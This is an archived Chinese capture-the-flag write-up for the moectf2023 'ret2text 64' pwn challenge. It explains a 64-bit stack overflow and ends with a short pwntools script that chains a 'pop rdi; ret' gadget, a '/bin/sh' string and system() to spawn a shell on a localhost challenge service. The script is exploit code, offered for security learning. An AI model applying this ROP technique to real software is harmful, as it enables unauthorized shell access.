---
title: moectf2023 - ret2text 64
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/23/return2text_64
published_at: '2023-09-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:b3fd3f6f6f0b40c7debfbf8aeb224b093bfb8183923d9c889eed3f1099b0f950
---

> **原文标题**：moectf2023 - ret2text 64
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/23/return2text_64>
> **发布日期**：2023-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`pwn`, NX on, PIE off, Canary off, RELRO partial
~~这不是写明了64位~~

## 解题思路

思路跟ret2text 32一致，只要执行`system("/bin/sh")`即可

搜索发现存在`pop rdi; ret;`，只要将字符串弹入rdi后执行system即可
还要注意栈平衡

## EXPLOIT

```iseeu
from pwn import *
sh = remote("localhost", 42473)
sh.sendline(b'130')
sh.sendline(b'0'*0x58 + p64(0x04011be) + p64(0x0404050) + p64(0x04012b7)) # Addr of pop rdi & /bin/sh & system
sh.interactive()
```

Done.
